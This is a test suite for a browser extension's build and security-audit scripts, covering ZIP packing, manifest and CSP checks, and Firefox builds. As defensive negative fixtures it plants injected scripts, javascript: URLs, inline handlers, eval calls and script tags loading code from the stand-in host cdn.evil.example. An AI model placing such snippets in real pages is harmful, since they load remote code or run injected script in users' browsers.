import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { describe, it } from 'node:test';
import { DEFAULT_OFFICIAL_SERVER_URL, validateServerUrlInput } from '@webdesk/shared';
import {
  buildFirefoxExtension,
  DEFAULT_FIREFOX_DATA_COLLECTION_PERMISSIONS,
  DEFAULT_FIREFOX_MIN_VERSION,
  transformManifestForFirefox,
} from '../scripts/build-firefox.mjs';
import { generateIcons, renderIcon, validatePngBuffer } from '../scripts/generate-icons.mjs';
import {
  assertZip32Bounds,
  buildDeterministicZip,
  packExtension,
  resolveZipDate,
  toDosDateTime,
} from '../scripts/pack-extension.mjs';
import {
  ALLOWED_STYLE_SRC_ORIGINS,
  scanDistAssetJsForRemoteCode,
  scanHtmlForForbiddenScripts,
  scanHtmlForInlineEventHandlers,
  scanHtmlForLinkAssets,
  verifyExtensionManifest,
  verifyManifestVersionSync,
} from '../scripts/verify-manifest.mjs';
import { validatePopupBookmarkForm } from '../src/shared/formValidation.ts';

function parseZipEntrySummaries(zipBuf: Buffer): Array<{
  name: string;
  method: number;
  dosTime: number;
  dosDate: number;
}> {
  // Locate End of Central Directory (0x06054b50)
  const eocdOffset = zipBuf.lastIndexOf(Buffer.from([0x50, 0x4b, 0x05, 0x06]));
  assert.ok(eocdOffset >= 0, 'ZIP must contain EOCD signature');
  const totalEntries = zipBuf.readUInt16LE(eocdOffset + 10);
  const centralDirOffset = zipBuf.readUInt32LE(eocdOffset + 16);

  const entries: Array<{ name: string; method: number; dosTime: number; dosDate: number }> = [];
  let cursor = centralDirOffset;
  for (let i = 0; i < totalEntries; i += 1) {
    assert.equal(zipBuf.readUInt32LE(cursor), 0x02014b50, 'Expected Central Directory signature');
    const method = zipBuf.readUInt16LE(cursor + 10);
    const dosTime = zipBuf.readUInt16LE(cursor + 12);
    const dosDate = zipBuf.readUInt16LE(cursor + 14);
    const nameLen = zipBuf.readUInt16LE(cursor + 28);
    const extraLen = zipBuf.readUInt16LE(cursor + 30);
    const commentLen = zipBuf.readUInt16LE(cursor + 32);
    const name = zipBuf.subarray(cursor + 46, cursor + 46 + nameLen).toString('utf8');
    entries.push({ name, method, dosTime, dosDate });
    cursor += 46 + nameLen + extraLen + commentLen;
  }
  return entries;
}

function createTempExtensionFixture(): {
  rootDir: string;
  extDir: string;
  distDir: string;
  cleanup: () => void;
} {
  const rootDir = fs.mkdtempSync(path.join(os.tmpdir(), 'webdesk-ext-test-'));
  const extDir = path.join(rootDir, 'extension');
  const publicDir = path.join(extDir, 'public');
  const distDir = path.join(extDir, 'dist');
  const iconsDir = path.join(distDir, 'icons');
  const assetsDir = path.join(distDir, 'assets');

  fs.mkdirSync(publicDir, { recursive: true });
  fs.mkdirSync(iconsDir, { recursive: true });
  fs.mkdirSync(assetsDir, { recursive: true });

  const pkgJson = { name: 'webdesk-chrome-extension', version: '1.0.0' };
  fs.writeFileSync(path.join(extDir, 'package.json'), JSON.stringify(pkgJson, null, 2), 'utf8');

  const manifest = {
    manifest_version: 3,
    minimum_chrome_version: '116',
    default_locale: 'zh_CN',
    name: '__MSG_extName__',
    short_name: '__MSG_extShortName__',
    version: '1.0.0',
    description: '__MSG_extDesc__',
    icons: { '16': 'icons/icon-16.png' },
    chrome_url_overrides: { newtab: 'newtab.html' },
    action: {
      default_title: '__MSG_actionTitle__',
      default_popup: 'popup.html',
      default_icon: { '16': 'icons/icon-16.png' },
    },
    options_ui: { page: 'options.html', open_in_tab: true },
    background: { service_worker: 'background.js', type: 'module' },
    permissions: ['storage', 'contextMenus', 'activeTab'],
    optional_permissions: ['bookmarks', 'management', 'tabs'],
    host_permissions: [`${DEFAULT_OFFICIAL_SERVER_URL}/*`],
    optional_host_permissions: ['https://*/*', 'http://*/*'],
    content_security_policy: {
      extension_pages: `default-src 'self'; script-src 'self'; worker-src 'self'; object-src 'none'; base-uri 'self'; frame-ancestors 'none'; form-action 'self'; img-src 'self' chrome://extension-icon chrome-extension: data: blob: https: http:; font-src 'self' data: https:; style-src 'self' 'unsafe-inline' ${ALLOWED_STYLE_SRC_ORIGINS.join(' ')}; connect-src 'self' https: http:; frame-src https:`,
    },
  };

  const zhMessages = {
    extName: { message: 'WebDesk 云桌面' },
    extShortName: { message: 'WebDesk' },
    extDesc: { message: '浏览器云桌面新标签页，支持浏览器书签直读' },
    actionTitle: { message: 'WebDesk 云桌面 - 快捷收藏' },
  };
  const enMessages = {
    extName: { message: 'WebDesk Cloud Desktop' },
    extShortName: { message: 'WebDesk' },
    extDesc: { message: 'Cloud desktop New Tab with browser bookmarks import' },
    actionTitle: { message: 'WebDesk Cloud Desktop - Quick Bookmark' },
  };

  for (const baseDir of [publicDir, distDir]) {
    fs.mkdirSync(path.join(baseDir, '_locales', 'zh_CN'), { recursive: true });
    fs.mkdirSync(path.join(baseDir, '_locales', 'en'), { recursive: true });
    fs.writeFileSync(
      path.join(baseDir, '_locales', 'zh_CN', 'messages.json'),
      JSON.stringify(zhMessages, null, 2),
      'utf8',
    );
    fs.writeFileSync(
      path.join(baseDir, '_locales', 'en', 'messages.json'),
      JSON.stringify(enMessages, null, 2),
      'utf8',
    );
  }

  fs.writeFileSync(
    path.join(publicDir, 'manifest.json'),
    JSON.stringify(manifest, null, 2),
    'utf8',
  );
  fs.writeFileSync(path.join(distDir, 'manifest.json'), JSON.stringify(manifest, null, 2), 'utf8');
  fs.writeFileSync(
    path.join(iconsDir, 'icon-16.png'),
    Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a]),
  );
  fs.writeFileSync(path.join(distDir, 'preload.js'), 'console.log("preload");\n', 'utf8');
  fs.writeFileSync(path.join(distDir, 'background.js'), 'import "./assets/shared.js";\n', 'utf8');
  fs.writeFileSync(path.join(assetsDir, 'shared.js'), 'export const ok = true;\n', 'utf8');
  fs.writeFileSync(path.join(assetsDir, 'app.js'), 'console.log("app");\n', 'utf8');
  fs.writeFileSync(
    path.join(distDir, 'newtab.html'),
    '<!doctype html><html><head><script src="./preload.js"></script></head><body><script type="module" src="./assets/app.js"></script></body></html>',
    'utf8',
  );
  fs.writeFileSync(
    path.join(distDir, 'popup.html'),
    '<!doctype html><html><body><script type="module" src="./assets/app.js"></script></body></html>',
    'utf8',
  );
  fs.writeFileSync(
    path.join(distDir, 'options.html'),
    '<!doctype html><html><body><script type="module" src="./assets/app.js"></script></body></html>',
    'utf8',
  );

  return {
    rootDir,
    extDir,
    distDir,
    cleanup: () => fs.rmSync(rootDir, { recursive: true, force: true }),
  };
}

describe('Extension OptionsApp & PopupApp Pure Form Validation', () => {
  it('only falls back to DEFAULT_OFFICIAL_SERVER_URL when input trims empty and rejects non-empty invalid inputs', () => {
    const extOptions = {
      emptyFallbackUrl: DEFAULT_OFFICIAL_SERVER_URL,
      checkExtensionHostPermission: true,
    };
    const emptyRes = validateServerUrlInput('   ', extOptions);
    assert.equal(emptyRes.ok, true);
    if (emptyRes.ok) {
      assert.equal(emptyRes.url, DEFAULT_OFFICIAL_SERVER_URL);
      assert.equal(emptyRes.usedDefaultFallback, true);
      assert.equal(emptyRes.requiresInsecureHttpConfirm, false);
    }

    // Non-empty invalid URLs MUST NEVER fall back to DEFAULT_OFFICIAL_SERVER_URL
    for (const invalid of [
      'ftp://bad.example.com',
      'javascript:alert(1)',
      'webdesk.dyos.top',
      'not a url',
      'http://',
      'http://[::1]:3000',
    ]) {
      const res = validateServerUrlInput(invalid, extOptions);
      assert.equal(res.ok, false, `Expected "${invalid}" to be rejected`);
    }

    // Valid custom HTTPS with trailing /api/v1/
    const httpsRes = validateServerUrlInput('https://desk.mycloud.io/sub/api/v1/', extOptions);
    assert.equal(httpsRes.ok, true);
    if (httpsRes.ok) {
      assert.equal(httpsRes.url, 'https://desk.mycloud.io/sub');
      assert.equal(httpsRes.usedDefaultFallback, false);
      assert.equal(httpsRes.requiresInsecureHttpConfirm, false);
    }

    // Loopback HTTP does not require insecure HTTP confirm; LAN HTTP does
    const localRes = validateServerUrlInput('http://127.0.0.1:3000', extOptions);
    assert.equal(localRes.ok, true);
    if (localRes.ok) {
      assert.equal(localRes.requiresInsecureHttpConfirm, false);
    }

    const lanRes = validateServerUrlInput('http://192.168.1.50:3000', extOptions);
    assert.equal(lanRes.ok, true);
    if (lanRes.ok) {
      assert.equal(lanRes.requiresInsecureHttpConfirm, true);
    }
  });

  it('validates PopupApp bookmark form inputs, rejects unsafe custom icons and missing folders, and normalizes dock size', () => {
    const badUrl = validatePopupBookmarkForm({
      title: 'Bad',
      url: 'javascript:alert(1)',
      favicon: '',
      isFaviconManuallyEdited: false,
      bgColor: '#3B82F6',
      size: '1x1',
      targetType: 'page',
      targetPageId: 'p1',
    });
    assert.equal(badUrl.ok, false);

    const missingFolder = validatePopupBookmarkForm({
      title: 'GitHub',
      url: 'https://github.com',
      favicon: '',
      isFaviconManuallyEdited: false,
      bgColor: '#3B82F6',
      size: '1x1',
      targetType: 'folder',
      targetPageId: 'p1',
      targetFolderId: '',
    });
    assert.equal(missingFolder.ok, false);

    const inlineNewFolder = validatePopupBookmarkForm({
      title: 'GitHub',
      url: 'https://github.com',
      favicon: '',
      isFaviconManuallyEdited: false,
      bgColor: '#3B82F6',
      size: '1x1',
      targetType: 'folder',
      targetPageId: 'p1',
      targetFolderId: '',
      newFolderName: '  开发收藏  ',
    });
    assert.equal(inlineNewFolder.ok, true);
    if (inlineNewFolder.ok) {
      assert.equal(inlineNewFolder.targetPageId, 'p1');
      assert.equal(inlineNewFolder.targetFolderId, undefined);
      assert.equal(inlineNewFolder.newFolderName, '开发收藏');
    }

    const badCustomSvg = validatePopupBookmarkForm({
      title: 'GitHub',
      url: 'https://github.com',
      favicon: 'data:image/svg+xml;base64,PHN2Zz4=',
      isFaviconManuallyEdited: true,
      bgColor: '#3B82F6',
      size: '2x1',
      targetType: 'page',
      targetPageId: 'p1',
    });
    assert.equal(badCustomSvg.ok, false);

    const validDock = validatePopupBookmarkForm({
      title: '   ',
      url: 'github.com/webdesk',
      favicon: '',
      isFaviconManuallyEdited: false,
      bgColor: '#3B82F6',
      size: '2x2',
      targetType: 'dock',
      targetPageId: 'p1',
      targetFolderId: 'f1',
    });
    assert.equal(validDock.ok, true);
    if (validDock.ok) {
      assert.equal(validDock.normalizedUrl, 'https://github.com/webdesk');
      assert.equal(validDock.finalTitle, 'github.com');
      assert.equal(validDock.safeIcon, 'https://github.com/favicon.ico');
      assert.equal(validDock.finalSize, '1x1');
      assert.equal(validDock.targetPageId, undefined);
      assert.equal(validDock.targetFolderId, undefined);
    }
  });
});

describe('Extension Build Scripts: verify-manifest.mjs & deterministic pack-extension.mjs', () => {
  it('passes valid dist fixture and rejects weak CSP, host_permissions drift, inline <script>, and external script URLs', () => {
    const fixture = createTempExtensionFixture();
    try {
      const okRes = verifyExtensionManifest({
        extensionDir: fixture.extDir,
        verifyDist: true,
        expectedOfficialServerUrl: DEFAULT_OFFICIAL_SERVER_URL,
      });
      assert.equal(
        okRes.ok,
        true,
        `Expected fixture to pass, errors=${JSON.stringify(okRes.errors)}`,
      );

      // Negative 1: inline <script> inside popup.html
      fs.writeFileSync(
        path.join(fixture.distDir, 'popup.html'),
        '<!doctype html><html><body><script>alert(1)</script></body></html>',
        'utf8',
      );
      const inlineRes = verifyExtensionManifest({
        extensionDir: fixture.extDir,
        verifyDist: true,
        expectedOfficialServerUrl: DEFAULT_OFFICIAL_SERVER_URL,
      });
      assert.equal(inlineRes.ok, false);
      assert.ok(inlineRes.errors.some((e: string) => e.includes('inline <script>')));

      // Restore popup.html, inject external https script into options.html
      fs.writeFileSync(
        path.join(fixture.distDir, 'popup.html'),
        '<!doctype html><html><body><script type="module" src="./assets/app.js"></script></body></html>',
        'utf8',
      );
      fs.writeFileSync(
        path.join(fixture.distDir, 'options.html'),
        '<!doctype html><html><body><script src="https://cdn.evil.example/a.js"></script></body></html>',
        'utf8',
      );
      const externalRes = verifyExtensionManifest({
        extensionDir: fixture.extDir,
        verifyDist: true,
        expectedOfficialServerUrl: DEFAULT_OFFICIAL_SERVER_URL,
      });
      assert.equal(externalRes.ok, false);
      assert.ok(externalRes.errors.some((e: string) => e.includes('external <script')));

      // Negative 3: CSP missing frame-ancestors / form-action & host_permissions mismatch
      fs.writeFileSync(
        path.join(fixture.distDir, 'options.html'),
        '<!doctype html><html><body><script type="module" src="./assets/app.js"></script></body></html>',
        'utf8',
      );
      const badManifest = JSON.parse(
        fs.readFileSync(path.join(fixture.distDir, 'manifest.json'), 'utf8'),
      );
      badManifest.content_security_policy.extension_pages =
        "script-src 'self' 'unsafe-inline'; object-src 'none'; base-uri 'self'";
      badManifest.host_permissions = ['https://other.example.com/*'];
      fs.writeFileSync(
        path.join(fixture.distDir, 'manifest.json'),
        JSON.stringify(badManifest, null, 2),
        'utf8',
      );

      const badManifestRes = verifyExtensionManifest({
        extensionDir: fixture.extDir,
        verifyDist: true,
        expectedOfficialServerUrl: DEFAULT_OFFICIAL_SERVER_URL,
      });
      assert.equal(badManifestRes.ok, false);
      assert.ok(badManifestRes.errors.some((e: string) => e.includes("default-src 'self'")));
      assert.ok(badManifestRes.errors.some((e: string) => e.includes("worker-src 'self'")));
      assert.ok(badManifestRes.errors.some((e: string) => e.includes("frame-ancestors 'none'")));
      assert.ok(badManifestRes.errors.some((e: string) => e.includes("form-action 'self'")));
      assert.ok(badManifestRes.errors.some((e: string) => e.includes('unsafe-inline')));
      assert.ok(
        badManifestRes.errors.some((e: string) => e.includes('DEFAULT_OFFICIAL_SERVER_URL')),
      );

      // Direct unit check for scanHtmlForForbiddenScripts
      const scanBad = scanHtmlForForbiddenScripts(
        '<script src="//cdn.example.com/x.js"></script><script src="./a.js">evil()</script>',
        'test.html',
      );
      assert.equal(scanBad.errors.length, 2);
    } finally {
      fixture.cleanup();
    }
  });

  it('produces bit-for-bit deterministic ZIP archives with fixed DOS timestamps, POSIX paths, and filtered artifacts', () => {
    const fixture = createTempExtensionFixture();
    try {
      // Add files that must be ignored (.map, .DS_Store) and nested POSIX path assets
      fs.writeFileSync(path.join(fixture.distDir, 'assets', 'app.js.map'), '{"version":3}', 'utf8');
      fs.writeFileSync(path.join(fixture.distDir, '.DS_Store'), 'junk', 'utf8');
      fs.writeFileSync(
        path.join(fixture.distDir, 'assets', 'large.js'),
        `export const repeated = "${'webdesk-'.repeat(200)}";\n`,
        'utf8',
      );

      const zip1 = buildDeterministicZip(fixture.distDir, { sourceDateEpoch: '' });

      // Mutate file mtime to a future timestamp -> deterministic ZIP must remain byte-for-byte identical
      const futureTime = new Date(Date.UTC(2030, 5, 15, 12, 30, 0));
      fs.utimesSync(path.join(fixture.distDir, 'manifest.json'), futureTime, futureTime);
      fs.utimesSync(path.join(fixture.distDir, 'assets', 'large.js'), futureTime, futureTime);

      const zip2 = buildDeterministicZip(fixture.distDir, { sourceDateEpoch: '' });

      assert.equal(Buffer.compare(zip1.buffer, zip2.buffer), 0);

      // Default timestamp is 1980-01-01T00:00:00Z -> dosTime=0, dosDate=0x0021
      assert.equal(zip1.dosTime, 0);
      assert.equal(zip1.dosDate, 0x0021);

      const entries = parseZipEntrySummaries(zip1.buffer);
      assert.ok(entries.length > 0);
      assert.ok(
        entries.every((e) => !e.name.includes('\\')),
        'All ZIP paths must be POSIX',
      );
      assert.ok(entries.every((e) => !e.name.endsWith('.map') && !e.name.endsWith('.DS_Store')));
      assert.ok(entries.every((e) => e.dosTime === 0 && e.dosDate === 0x0021));

      const pngEntry = entries.find((e) => e.name === 'icons/icon-16.png');
      assert.equal(pngEntry?.method, 0, '.png files must be stored uncompressed (method 0)');

      const largeJsEntry = entries.find((e) => e.name === 'assets/large.js');
      assert.equal(largeJsEntry?.method, 8, 'compressible .js files must use deflate (method 8)');

      // SOURCE_DATE_EPOCH override works deterministically in UTC
      const customEpochDate = resolveZipDate('1704067200'); // 2024-01-01T00:00:00Z
      const expectedDos = toDosDateTime(customEpochDate);
      const zipCustom = buildDeterministicZip(fixture.distDir, { sourceDateEpoch: '1704067200' });
      assert.equal(zipCustom.dosDate, expectedDos.dosDate);
      assert.equal(zipCustom.dosTime, expectedDos.dosTime);
      assert.notEqual(Buffer.compare(zip1.buffer, zipCustom.buffer), 0);

      assert.throws(() => resolveZipDate('not-an-epoch'), /Invalid SOURCE_DATE_EPOCH/);
    } finally {
      fixture.cleanup();
    }
  });

  it('detects dynamic import(), forbidden SW globals, public/dist manifest parity, missing <link href>, inline on*= handlers, and prerelease version_name rules', () => {
    const fixture = createTempExtensionFixture();
    try {
      // 1. Dynamic import() and forbidden SW globals in background.js
      fs.writeFileSync(
        path.join(fixture.distDir, 'background.js'),
        [
          'import "./assets/shared.js";',
          '// Comment mentioning localStorage and eval( should be ignored',
          'const msg = "XMLHttpRequest in string should be ignored";',
          'const mod = import("./assets/shared.js");',
          'const a = localStorage.getItem("x");',
          'const b = sessionStorage.getItem("y");',
          'const c = new XMLHttpRequest();',
          'const d = HTMLElement;',
          'const e = eval("1+1");',
          'const f = new Function("return 1");',
        ].join('\n'),
        'utf8',
      );
      const swBad = verifyExtensionManifest({
        extensionDir: fixture.extDir,
        verifyDist: true,
        expectedOfficialServerUrl: DEFAULT_OFFICIAL_SERVER_URL,
      });
      assert.equal(swBad.ok, false);
      assert.ok(swBad.errors.some((e: string) => e.includes('dynamic import()')));
      assert.ok(swBad.errors.some((e: string) => e.includes('localStorage')));
      assert.ok(swBad.errors.some((e: string) => e.includes('sessionStorage')));
      assert.ok(swBad.errors.some((e: string) => e.includes('XMLHttpRequest')));
      assert.ok(swBad.errors.some((e: string) => e.includes('HTMLElement')));
      assert.ok(swBad.errors.some((e: string) => e.includes('eval(')));
      assert.ok(swBad.errors.some((e: string) => e.includes('new Function(')));

      // Restore clean background.js (comments/strings with forbidden words must NOT false-positive)
      fs.writeFileSync(
        path.join(fixture.distDir, 'background.js'),
        'import "./assets/shared.js";\n// avoid localStorage, eval(, new Function(\nconst s = "import() HTMLElement XMLHttpRequest";\n',
        'utf8',
      );

      // 2. <link rel="stylesheet|modulepreload|icon" href> missing asset & external href + inline on*= attribute
      fs.writeFileSync(
        path.join(fixture.distDir, 'popup.html'),
        [
          '<!doctype html><html><head>',
          '<link rel="stylesheet" href="./assets/missing.css">',
          '<link rel="modulepreload" href="https://cdn.evil.example/mod.js">',
          '<link rel="icon" href="./icons/icon-16.png">',
          '</head><body>',
          '<button onclick="alert(1)">Click</button>',
          '<script type="module" src="./assets/app.js"></script>',
          '</body></html>',
        ].join(''),
        'utf8',
      );
      const htmlBad = verifyExtensionManifest({
        extensionDir: fixture.extDir,
        verifyDist: true,
        expectedOfficialServerUrl: DEFAULT_OFFICIAL_SERVER_URL,
      });
      assert.equal(htmlBad.ok, false);
      assert.ok(htmlBad.errors.some((e: string) => e.includes('missing.css')));
      assert.ok(htmlBad.errors.some((e: string) => e.includes('external <link')));
      assert.ok(
        htmlBad.errors.some((e: string) => e.includes('inline event handler attribute "onclick"')),
      );

      // Direct scanner unit checks
      assert.equal(
        scanHtmlForInlineEventHandlers(
          '<div onload="x()">ok</div><!-- <a onclick="y()"> -->',
          't.html',
        ).length,
        1,
      );
      const linkScan = scanHtmlForLinkAssets(
        '<link rel="stylesheet" href="./a.css"><link rel="icon" href="data:image/png;base64,AA==">',
        't.html',
      );
      assert.equal(linkScan.errors.length, 0);
      assert.deepEqual(linkScan.localLinkHrefs, [{ rel: 'stylesheet', href: './a.css' }]);

      // Restore popup.html
      fs.writeFileSync(
        path.join(fixture.distDir, 'popup.html'),
        '<!doctype html><html><body><script type="module" src="./assets/app.js"></script></body></html>',
        'utf8',
      );

      // 3. public/manifest.json vs dist/manifest.json parity check
      const distManifest = JSON.parse(
        fs.readFileSync(path.join(fixture.distDir, 'manifest.json'), 'utf8'),
      );
      distManifest.short_name = 'DriftedName';
      fs.writeFileSync(
        path.join(fixture.distDir, 'manifest.json'),
        JSON.stringify(distManifest, null, 2),
        'utf8',
      );
      const parityBad = verifyExtensionManifest({
        extensionDir: fixture.extDir,
        verifyDist: true,
        expectedOfficialServerUrl: DEFAULT_OFFICIAL_SERVER_URL,
      });
      assert.equal(parityBad.ok, false);
      assert.ok(parityBad.errors.some((e: string) => e.includes('Manifest parity mismatch')));

      // 4. Prerelease version_name validation rules
      assert.deepEqual(
        verifyManifestVersionSync({ version: '1.2.0', version_name: '1.2.0-rc.1' }, '1.2.0-rc.1'),
        [],
      );
      assert.ok(
        verifyManifestVersionSync({ version: '1.2.0' }, '1.2.0-rc.1').some((e: string) =>
          e.includes('Prerelease version mismatch'),
        ),
      );
      assert.ok(
        verifyManifestVersionSync(
          { version: '1.2.0-rc.1', version_name: '1.2.0-rc.1' },
          '1.2.0-rc.1',
        ).some((e: string) => e.includes('Invalid MV3 manifest.version')),
      );
      assert.ok(
        verifyManifestVersionSync({ version: '1.2.0', version_name: '1.2.0-rc.1' }, '1.2.0').some(
          (e: string) => e.includes('Stable release version_name mismatch'),
        ),
      );
    } finally {
      fixture.cleanup();
    }
  });

  it('runs verifyExtensionManifest before zipping in packExtension and enforces ZIP32 bounds', () => {
    const fixture = createTempExtensionFixture();
    try {
      // Valid fixture packs cleanly
      const packed = packExtension({
        extensionDir: fixture.extDir,
        expectedOfficialServerUrl: DEFAULT_OFFICIAL_SERVER_URL,
      });
      assert.equal(packed.version, '1.0.0');
      assert.ok(fs.existsSync(packed.outZipPath));

      // Prerelease version_name is reflected in zip filename
      const pkg = { name: 'webdesk-chrome-extension', version: '1.2.0-rc.1' };
      fs.writeFileSync(
        path.join(fixture.extDir, 'package.json'),
        JSON.stringify(pkg, null, 2),
        'utf8',
      );
      const manifest = JSON.parse(
        fs.readFileSync(path.join(fixture.extDir, 'public', 'manifest.json'), 'utf8'),
      );
      manifest.version = '1.2.0';
      manifest.version_name = '1.2.0-rc.1';
      fs.writeFileSync(
        path.join(fixture.extDir, 'public', 'manifest.json'),
        JSON.stringify(manifest, null, 2),
        'utf8',
      );
      fs.writeFileSync(
        path.join(fixture.distDir, 'manifest.json'),
        JSON.stringify(manifest, null, 2),
        'utf8',
      );
      const packedRc = packExtension({
        extensionDir: fixture.extDir,
        expectedOfficialServerUrl: DEFAULT_OFFICIAL_SERVER_URL,
      });
      assert.equal(packedRc.version, '1.2.0-rc.1');
      assert.ok(packedRc.outZipPath.endsWith('webdesk-extension-v1.2.0-rc.1.zip'));

      // Tampering dist HTML causes packExtension() to fail pre-audit before writing ZIP
      fs.writeFileSync(
        path.join(fixture.distDir, 'popup.html'),
        '<!doctype html><html><body><script>evil()</script></body></html>',
        'utf8',
      );
      assert.throws(
        () =>
          packExtension({
            extensionDir: fixture.extDir,
            expectedOfficialServerUrl: DEFAULT_OFFICIAL_SERVER_URL,
          }),
        /Manifest\/dist audit failed before packing/,
      );

      // ZIP32 bounds assertions reject entry count > 0xffff and offset/size > 0xffffffff
      assert.throws(() => assertZip32Bounds({ entryCount: 0x10000 }), /entry count limit exceeded/);
      assert.throws(() => assertZip32Bounds({ localOffset: 0x100000000 }), /offset limit exceeded/);
      assert.throws(
        () => buildDeterministicZip(fixture.distDir, { maxEntries: 1 }),
        /entry count limit exceeded/,
      );
    } finally {
      fixture.cleanup();
    }
  });

  it('validates PNG IHDR headers/dimensions in generate-icons.mjs and transforms Firefox MV3 manifest', () => {
    const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'webdesk-icons-ff-test-'));
    try {
      // 1. Valid generated PNG passes IHDR validation
      const png32 = renderIcon(32);
      const validRes = validatePngBuffer(png32, 32);
      assert.equal(validRes.ok, true);
      if (validRes.ok) {
        assert.equal(validRes.width, 32);
        assert.equal(validRes.height, 32);
      }

      // Wrong expected dimension fails
      const wrongDim = validatePngBuffer(png32, 48);
      assert.equal(wrongDim.ok, false);

      // Corrupted IHDR CRC fails
      const badCrcBuf = Buffer.from(png32);
      badCrcBuf[30] ^= 0xff;
      assert.equal(validatePngBuffer(badCrcBuf, 32).ok, false);

      // Invalid signature / truncated buffer fails
      assert.equal(validatePngBuffer(Buffer.from('not-a-png'), 16).ok, false);

      // generateIcons regenerates corrupted existing icon files instead of skipping
      const iconDir = path.join(tmpDir, 'icons');
      fs.mkdirSync(iconDir, { recursive: true });
      fs.writeFileSync(path.join(iconDir, 'icon-16.png'), Buffer.from('corrupt-bytes'));
      const firstRun = generateIcons({ outputDir: iconDir, sizes: [16, 32], silent: true });
      assert.equal(firstRun.skipped, false);
      assert.equal(firstRun.files.length, 2);

      // Second run skips because all icons pass IHDR validation
      const secondRun = generateIcons({ outputDir: iconDir, sizes: [16, 32], silent: true });
      assert.equal(secondRun.skipped, true);

      // 2. Firefox MV3 manifest transform, isolated dist-firefox build, and full --target=firefox audit
      assert.equal(DEFAULT_FIREFOX_MIN_VERSION, '140.0');
      const fixture = createTempExtensionFixture();
      try {
        const chromeManifest = JSON.parse(
          fs.readFileSync(path.join(fixture.distDir, 'manifest.json'), 'utf8'),
        );
        const ffManifest = transformManifestForFirefox(chromeManifest);
        assert.equal('minimum_chrome_version' in ffManifest, false);
        assert.deepEqual(ffManifest.background, {
          scripts: ['background.js'],
          type: 'module',
        });
        const ffCsp = (
          ffManifest.content_security_policy as { extension_pages?: string } | undefined
        )?.extension_pages;
        assert.ok(ffCsp?.includes("img-src 'self' moz-extension: data: blob: https: http:"));
        assert.equal(ffCsp?.includes('chrome://extension-icon'), false);
        assert.equal(ffCsp?.includes('chrome-extension:'), false);
        const gecko = (
          ffManifest.browser_specific_settings as {
            gecko: {
              id: string;
              strict_min_version: string;
              data_collection_permissions: { required: string[]; optional: string[] };
            };
          }
        ).gecko;
        assert.equal(gecko.id, 'webdesk@dyos.top');
        assert.equal(gecko.strict_min_version, '140.0');
        assert.deepEqual(gecko.data_collection_permissions, {
          required: [...DEFAULT_FIREFOX_DATA_COLLECTION_PERMISSIONS.required],
          optional: [...DEFAULT_FIREFOX_DATA_COLLECTION_PERMISSIONS.optional],
        });

        // Chrome copy in non-localized manifest fields is automatically scrubbed for Firefox
        const ffScrubbed = transformManifestForFirefox({
          ...chromeManifest,
          description: '支持一键收藏与 Chrome 书签直读',
        });
        assert.equal(ffScrubbed.description, '支持一键收藏与 浏览器书签直读');

        // Input Chrome manifest was NOT mutated
        assert.equal(chromeManifest.minimum_chrome_version, '116');
        assert.equal(chromeManifest.background.service_worker, 'background.js');

        const ffBuild = buildFirefoxExtension({ extensionDir: fixture.extDir });
        assert.ok(fs.existsSync(ffBuild.manifestPath));
        // Chrome dist/manifest.json remains untouched
        const chromeDistAfter = JSON.parse(
          fs.readFileSync(path.join(fixture.distDir, 'manifest.json'), 'utf8'),
        );
        assert.equal(chromeDistAfter.background.service_worker, 'background.js');

        // Full Firefox audit succeeds on valid dist-firefox
        const ffAuditOk = verifyExtensionManifest({
          extensionDir: fixture.extDir,
          target: 'firefox',
          verifyDist: true,
          expectedOfficialServerUrl: DEFAULT_OFFICIAL_SERVER_URL,
        });
        assert.equal(
          ffAuditOk.ok,
          true,
          `Expected Firefox dist audit to pass, errors=${JSON.stringify(ffAuditOk.errors)}`,
        );

        // Packing Firefox target uses dist-firefox and produces firefox-prefixed archive
        const ffPacked = packExtension({
          extensionDir: fixture.extDir,
          target: 'firefox',
          expectedOfficialServerUrl: DEFAULT_OFFICIAL_SERVER_URL,
        });
        assert.ok(ffPacked.outZipPath.endsWith('webdesk-extension-firefox-v1.0.0.zip'));
        assert.ok(fs.existsSync(ffPacked.outZipPath));

        // Firefox audit rejects strict_min_version < 140.0, invalid gecko.id, invalid/missing data_collection_permissions,
        // forbidden globals in background.scripts chunks, and reports dynamic `dist-firefox/` paths (not hardcoded `dist/`)
        const badFfManifest = structuredClone(ffManifest);
        (
          badFfManifest.browser_specific_settings as {
            gecko: {
              id: string;
              strict_min_version: string;
              data_collection_permissions?: { required: string[]; optional?: string[] };
            };
          }
        ).gecko = {
          id: 'not-a-valid-addon-id',
          strict_min_version: '128.0',
          data_collection_permissions: {
            required: ['none', 'authenticationInfo'],
            optional: ['unknownCategory'],
          },
        };
        fs.writeFileSync(ffBuild.manifestPath, JSON.stringify(badFfManifest, null, 2), 'utf8');
        fs.writeFileSync(
          path.join(ffBuild.outDir, 'assets', 'shared.js'),
          'export const bad = window.location.href;\n',
          'utf8',
        );
        fs.writeFileSync(
          path.join(ffBuild.outDir, 'newtab.html'),
          '<!doctype html><html><body><script type="module" src="./assets/app.js"></script></body></html>',
          'utf8',
        );
        const ffAuditBad = verifyExtensionManifest({
          extensionDir: fixture.extDir,
          target: 'firefox',
          verifyDist: true,
          expectedOfficialServerUrl: DEFAULT_OFFICIAL_SERVER_URL,
        });
        assert.equal(ffAuditBad.ok, false);
        assert.ok(ffAuditBad.errors.some((e: string) => e.includes('gecko.id')));
        assert.ok(ffAuditBad.errors.some((e: string) => e.includes('strict_min_version >= 140.0')));
        assert.ok(
          ffAuditBad.errors.some((e: string) =>
            e.includes('data_collection_permissions.required cannot combine "none"'),
          ),
        );
        assert.ok(
          ffAuditBad.errors.some((e: string) =>
            e.includes('data_collection_permissions.optional entry "unknownCategory"'),
          ),
        );
        assert.ok(ffAuditBad.errors.some((e: string) => e.includes('disallowed DOM global')));
        assert.ok(
          ffAuditBad.errors.some((e: string) => e.includes('extension/dist-firefox/newtab.html')),
          `Expected dynamic dist-firefox/ error path, got: ${JSON.stringify(ffAuditBad.errors)}`,
        );
      } finally {
        fixture.cleanup();
      }
    } finally {
      fs.rmSync(tmpDir, { recursive: true, force: true });
    }
  });

  it('audits dist/assets/*.js for non-constant dynamic import(), eval(), new Function(), tight CSP allowlist, and _locales completeness', () => {
    // 1. Direct scanner unit tests: allow Vite constant local chunk import(), reject dynamic expressions & eval
    const cleanChunk = [
      'const re = /["\']/g;',
